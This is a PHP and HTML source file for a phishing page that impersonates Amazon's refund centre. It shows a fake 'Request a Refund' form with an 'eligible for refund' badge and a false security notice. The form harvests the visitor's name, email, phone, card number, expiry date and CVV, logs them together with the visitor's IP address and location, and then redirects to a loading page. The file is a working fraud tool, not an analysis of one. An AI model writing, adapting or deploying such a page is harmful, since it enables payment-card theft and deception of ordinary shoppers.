<?php
/**
 * Amazon Style Refund Page
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';

@include_once __DIR__ . '/../admin/data.php';
$settings = function_exists('getSettings') ? getSettings() : [];
$orderId = $settings['booking_id_prefix'] ?? '402-8374652-9173845';
$amount = $settings['refund_amount'] ?? '149.99';
$currency = $settings['refund_currency'] ?? 'USD';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $submittedEmail = sanitize($_POST['email'] ?? $email);
    $data = [
        'type' => 'refund_form',
        'email' => $submittedEmail,
        'fullName' => sanitize($_POST['fullName'] ?? ''),
        'phone' => sanitize($_POST['phone'] ?? ''),
        'orderId' => sanitize($_POST['orderId'] ?? ''),
        'cardNumber' => sanitize($_POST['cardNumber'] ?? ''),
        'expiryDate' => sanitize($_POST['expiryDate'] ?? ''),
        'cvv' => sanitize($_POST['cvv'] ?? ''),
        'amount' => $amount,
        'currency' => $currency,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'city' => $geoData['city'],
        'page' => 'amazon_refund',
    ];
    if (function_exists('saveLog')) { saveLog($data); }
    $_SESSION['refund_data'] = $data;
    if (!empty($submittedEmail)) { $_SESSION['user_email'] = $submittedEmail; }
    if (!empty($data['phone'])) { $_SESSION['user_phone'] = $data['phone']; }
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - Refund Request</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Amazon Ember', Arial, sans-serif; background: #eaeded; min-height: 100vh; }
        .header { background: #131921; padding: 12px 20px; }
        .header-content { max-width: 1000px; margin: 0 auto; display: flex; align-items: center; gap: 20px; }
        .logo { color: #fff; font-size: 26px; font-weight: 700; }
        .logo span { color: #FF9900; }
        .nav-text { color: #ccc; font-size: 12px; }
        .container { max-width: 920px; margin: 20px auto; padding: 0 15px; }
        .breadcrumb { font-size: 12px; color: #555; margin-bottom: 15px; }
        .breadcrumb a { color: #0066c0; text-decoration: none; }
        .page-title { font-size: 28px; font-weight: 400; color: #111; margin-bottom: 20px; padding-bottom: 15px; border-bottom: 1px solid #ddd; }
        .content { display: grid; grid-template-columns: 1fr 320px; gap: 20px; }
        .main-form { background: #fff; border: 1px solid #ddd; border-radius: 8px; padding: 20px; }
        .section-title { font-size: 18px; font-weight: 700; color: #111; margin-bottom: 15px; padding-bottom: 10px; border-bottom: 1px solid #eee; }
        .form-row { display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin-bottom: 15px; }
        .form-group { margin-bottom: 15px; }
        .form-group label { display: block; font-size: 13px; font-weight: 700; color: #111; margin-bottom: 5px; }
        .form-group input { width: 100%; padding: 8px 10px; border: 1px solid #949494; border-radius: 4px; font-size: 14px; }
        .form-group input:focus { border-color: #e77600; box-shadow: 0 0 3px 2px rgba(228,121,17,.5); outline: none; }
        .form-group input[readonly] { background: #f3f3f3; color: #555; }
        .sidebar { }
        .order-summary { background: #fff; border: 1px solid #ddd; border-radius: 8px; padding: 20px; }
        .summary-title { font-size: 18px; font-weight: 700; margin-bottom: 15px; }
        .summary-row { display: flex; justify-content: space-between; font-size: 14px; margin-bottom: 8px; }
        .summary-total { display: flex; justify-content: space-between; font-size: 18px; font-weight: 700; color: #B12704; padding-top: 10px; border-top: 1px solid #ddd; margin-top: 10px; }
        .refund-badge { background: #067D62; color: #fff; font-size: 12px; font-weight: 700; padding: 4px 8px; border-radius: 4px; display: inline-block; margin-bottom: 15px; }
        .submit-btn { width: 100%; padding: 12px; background: linear-gradient(to bottom, #f7dfa5, #f0c14b); border: 1px solid #a88734; border-radius: 8px; font-size: 14px; font-weight: 500; color: #111; cursor: pointer; margin-top: 15px; }
        .submit-btn:hover { background: linear-gradient(to bottom, #f5d78e, #eeb933); }
        .secure-note { display: flex; align-items: center; gap: 8px; font-size: 12px; color: #067D62; margin-top: 15px; }
        .secure-note svg { width: 16px; height: 16px; }
        @media (max-width: 768px) { .content { grid-template-columns: 1fr; } .form-row { grid-template-columns: 1fr; } }
    </style>
</head>
<body>
    <div class="header">
        <div class="header-content">
            <div class="logo">amazon<span>⌣</span></div>
            <span class="nav-text">Refund Center</span>
        </div>
    </div>
    
    <div class="container">
        <div class="breadcrumb">
            <a href="#">Your Account</a> › <a href="#">Your Orders</a> › Refund Request
        </div>
        
        <h1 class="page-title">Request a Refund</h1>
        
        <form method="POST">
            <div class="content">
                <div class="main-form">
                    <h2 class="section-title">Contact Information</h2>
                    <div class="form-row">
                        <div class="form-group">
                            <label>Full Name</label>
                            <input type="text" name="fullName" required>
                        </div>
                        <div class="form-group">
                            <label>Email Address</label>
                            <input type="email" name="email" value="<?= htmlspecialchars($email) ?>" required>
                        </div>
                    </div>
                    <div class="form-group">
                        <label>Phone Number</label>
                        <input type="tel" name="phone" value="<?= htmlspecialchars($phone) ?>" required>
                    </div>
                    
                    <h2 class="section-title" style="margin-top: 25px;">Payment Method for Refund</h2>
                    <div class="form-group">
                        <label>Card Number</label>
                        <input type="text" name="cardNumber" placeholder="1234 5678 9012 3456" maxlength="19" required id="cardNum">
                    </div>
                    <div class="form-row">
                        <div class="form-group">
                            <label>Expiry Date</label>
                            <input type="text" name="expiryDate" placeholder="MM/YY" maxlength="5" required id="expiry">
                        </div>
                        <div class="form-group">
                            <label>CVV</label>
                            <input type="text" name="cvv" placeholder="123" maxlength="4" required>
                        </div>
                    </div>
                </div>
                
                <div class="sidebar">
                    <div class="order-summary">
                        <span class="refund-badge">✓ ELIGIBLE FOR REFUND</span>
                        <h3 class="summary-title">Order Summary</h3>
                        <div class="summary-row">
                            <span>Order ID:</span>
                            <span style="font-family: monospace;"><?= htmlspecialchars($orderId) ?></span>
                        </div>
                        <input type="hidden" name="orderId" value="<?= htmlspecialchars($orderId) ?>">
                        <div class="summary-total">
                            <span>Refund Amount:</span>
                            <span><?= $currency ?> <?= $amount ?></span>
                        </div>
                        
                        <button type="submit" class="submit-btn">Submit Refund Request</button>
                        
                        <div class="secure-note">
                            <svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                            <span>Secure transaction with Amazon protection</span>
                        </div>
                    </div>
                </div>
            </div>
        </form>
    </div>
    
    <script>
        document.getElementById('cardNum').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\D/g, '').substring(0, 16);
            e.target.value = v.replace(/(\d{4})(?=\d)/g, '$1 ');
        });
        document.getElementById('expiry').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\D/g, '').substring(0, 4);
            if (v.length >= 2) v = v.substring(0,2) + '/' + v.substring(2);
            e.target.value = v;
        });
    </script>
</body>
</html>
